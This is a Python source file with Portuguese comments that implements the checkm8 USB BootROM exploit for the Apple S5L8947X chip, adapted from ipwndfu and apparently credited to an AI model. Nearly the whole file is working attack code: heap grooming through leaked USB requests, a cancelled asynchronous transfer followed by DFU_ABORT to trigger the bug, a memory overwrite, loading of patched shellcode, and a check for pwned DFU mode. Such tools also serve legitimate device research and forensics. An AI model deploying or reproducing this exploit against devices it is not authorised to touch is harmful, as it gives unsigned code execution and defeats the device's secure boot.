# SPDX-License-Identifier: GPL-3.0-or-later
"""Execução checkm8 restrita ao S5L8947X, derivada do ipwndfu de axi0mX."""
import array
import ctypes
from pathlib import Path
import struct
import time
import usb
import dfu

ROOT = Path(__file__).resolve().parents[2]
BIN = ROOT/'.trabalho/fase3/fontes/ipwndfu/bin'
request = None
transfer_ptr = None
never_free_device = None
async_callback = None
async_completed = 0
async_transferred = 0


class _Timeval(ctypes.Structure):
    _fields_ = [('tv_sec', ctypes.c_long), ('tv_usec', ctypes.c_long)]


def _transfer_callback(ptr):
    global async_completed, async_transferred
    async_transferred = ptr.contents.actual_length
    async_completed = 1


def _create_ctrl_transfer(device, request_data, timeout):
    ptr = usb.backend.libusb1._lib.libusb_alloc_transfer(0)
    assert ptr is not None
    transfer = ptr.contents
    transfer.dev_handle = device._ctx.handle.handle
    transfer.endpoint = 0
    transfer.type = 0
    transfer.timeout = timeout
    transfer.buffer = request_data.buffer_info()[0]
    transfer.length = len(request_data)
    transfer.user_data = None
    global async_callback
    if async_callback is None:
        async_callback = usb.backend.libusb1._libusb_transfer_cb_fn_p(_transfer_callback)
    transfer.callback = async_callback
    transfer.flags = 1 << 1
    return ptr


def _async_ctrl(device, bm, req, value, index, data, timeout):
    if usb.backend.libusb1._lib is not device._ctx.backend.lib:
        raise RuntimeError('checkm8 exige backend libusb1')
    global request, transfer_ptr, never_free_device, async_completed, async_transferred
    start = time.monotonic()
    never_free_device = device
    async_completed = 0
    async_transferred = 0
    request_data = array.array('B', struct.pack('<BBHHH', bm, req, value, index, len(data)) + data)
    request = request_data
    transfer_ptr = _create_ctrl_transfer(device, request_data, int(timeout) if timeout >= 1 else 0)
    rc = usb.backend.libusb1._lib.libusb_submit_transfer(transfer_ptr)
    if rc != 0:
        raise RuntimeError('libusb_submit_transfer retornou %d' % rc)
    while time.monotonic() - start < timeout / 1000.0:
        pass
    usb.backend.libusb1._lib.libusb_cancel_transfer.argtypes = [ctypes.POINTER(usb.backend.libusb1._libusb_transfer)]
    rc = usb.backend.libusb1._lib.libusb_cancel_transfer(transfer_ptr)
    # NOT_FOUND significa que a transferência já terminou durante a espera.
    if rc not in (0, -5):
        raise RuntimeError('libusb_cancel_transfer retornou %d' % rc)
    lib = usb.backend.libusb1._lib
    lib.libusb_handle_events_timeout.argtypes = [ctypes.c_void_p, ctypes.POINTER(_Timeval)]
    deadline = time.monotonic() + 2
    while not async_completed:
        if time.monotonic() >= deadline:
            raise RuntimeError('Callback da transferência assíncrona não concluído')
        tv = _Timeval(0, 100000)
        rc = lib.libusb_handle_events_timeout(device._ctx.backend.ctx, ctypes.byref(tv))
        if rc != 0:
            raise RuntimeError('libusb_handle_events_timeout retornou %d' % rc)
    lib.libusb_free_transfer(transfer_ptr)
    return async_transferred


def _no_error_ctrl(device, bm, req, value, index, data_or_length, timeout):
    try:
        device.ctrl_transfer(bm, req, value, index, data_or_length, timeout)
    except usb.core.USBError:
        pass


def _stall(device):
    _no_error_ctrl(device, 0x02, 3, 0, 0x80, 0, 10)


def _leak(device):
    _no_error_ctrl(device, 0x80, 6, 0x304, 0x40A, 0x40, 1)


def _no_leak(device):
    _no_error_ctrl(device, 0x80, 6, 0x304, 0x40A, 0x41, 1)


def _thumb_trampoline(src, dest):
    assert src % 2 == 1 and dest % 2 == 1
    return struct.pack('<2I', 0xF000F8DF if src % 4 == 1 else 0xF002F8DF, dest)


def _shellcode(name, constants):
    shellcode = (BIN/(name + '.bin')).read_bytes()
    offset = len(shellcode) - 4 * len(constants)
    for i, value in enumerate(constants):
        old, = struct.unpack_from('<I', shellcode, offset + 4 * i)
        assert old == 0xBAD00001 + i
    return shellcode[:offset] + struct.pack('<%dI' % len(constants), *constants)


def payload():
    usb_constants = [0x34000000, 0x65786563, 0x646F6E65, 0x6D656D63, 0x6D656D73, 0x79EC + 1]
    checkm8_constants = [0x3402D87C, 0x3402DDF8, 0x72A8 + 1, 0x3402C2DA,
                         0x34039800, 0x180, 0x140, 0x3402D92C]
    handler = (_thumb_trampoline(0x34039801, 0x7BC9) +
               _shellcode('usb_0xA1_2_armv7', usb_constants)[8:])
    code = _shellcode('checkm8_armv7', checkm8_constants)
    assert len(code) <= 0x180 and len(handler) <= 0x140
    return code + bytes(0x180 - len(code)) + handler


def exploit(emit=print):
    emit('*** checkm8 por axi0mX; adaptação Python 3 por Kimi K3.1 Pro ***')
    device = dfu.acquire_device()
    start = time.monotonic()
    identity = dfu.public_identity(dfu.serial_number(device))
    emit('Dispositivo: ' + repr(identity))
    serial = dfu.serial_number(device)
    if 'PWND:[' in serial:
        emit('A unidade já está em pwned DFU; exploração não repetida.')
        return identity
    if not serial.startswith('CPID:8947 ') or 'SRTG:[iBoot-1458.2]' not in serial:
        raise RuntimeError('Esperado CPID 8947 com SRTG iBoot-1458.2 em SecureROM DFU')
    code = payload()
    overwrite = bytes(0x660) + struct.pack('<20xI4x', 0x34000000)
    emit('Fase 1: preparação do heap (626 solicitações).')
    _stall(device)
    for index in range(626):
        _leak(device)
        if (index + 1) % 100 == 0:
            emit('Heap: %d/626 solicitações.' % (index + 1))
    _no_leak(device)
    emit('Fase 1 concluída; reset USB.')
    dfu.usb_reset(device)
    dfu.release_device(device)

    device = dfu.acquire_device()
    emit('Fase 2: unidade reencontrada; preparação do overwrite.')
    dfu.serial_number(device)
    emit('Fase 2: enviando transferência assíncrona de preparação.')
    # libirecovery usa usleep(100): 100 microssegundos = 0,1 ms.
    sent = _async_ctrl(device, 0x21, 1, 0, 0, b'A' * 0x800, 0.1)
    emit('Fase 2: transferência assíncrona concluiu com %d bytes.' % sent)
    emit('Fase 2: enviando DFU_ABORT com espera limitada no host.')
    _no_error_ctrl(device, 0x21, 4, 0, 0, 0, 100)
    emit('Fase 2: DFU_ABORT concluído.')
    dfu.release_device(device)
    emit('Fase 2 concluída; aguardando reenumeração.')
    time.sleep(0.5)

    device = dfu.acquire_device()
    emit('Fase 3: grooming, overwrite e envio do payload.')
    _stall(device)
    _leak(device)
    _no_error_ctrl(device, 0, 0, 0, 0, overwrite, 100)
    emit('Overwrite enviado; payload de %d bytes.' % len(code))
    for index in range(0, len(code), 0x800):
        _no_error_ctrl(device, 0x21, 1, 0, 0, code[index:index + 0x800], 100)
    emit('Payload enviado; reset para execução.')
    dfu.usb_reset(device)
    dfu.release_device(device)

    device = dfu.acquire_device()
    emit('Fase 4: conferindo PWND na unidade reenumerada.')
    serial = dfu.serial_number(device)
    identity = dfu.public_identity(serial)
    emit('Identidade final: ' + repr(identity))
    if 'PWND:[checkm8]' not in serial:
        raise RuntimeError('A unidade não entrou em PWND:[checkm8]')
    emit('PWND:[checkm8] confirmado em %.2f s' % (time.monotonic() - start))
    return identity
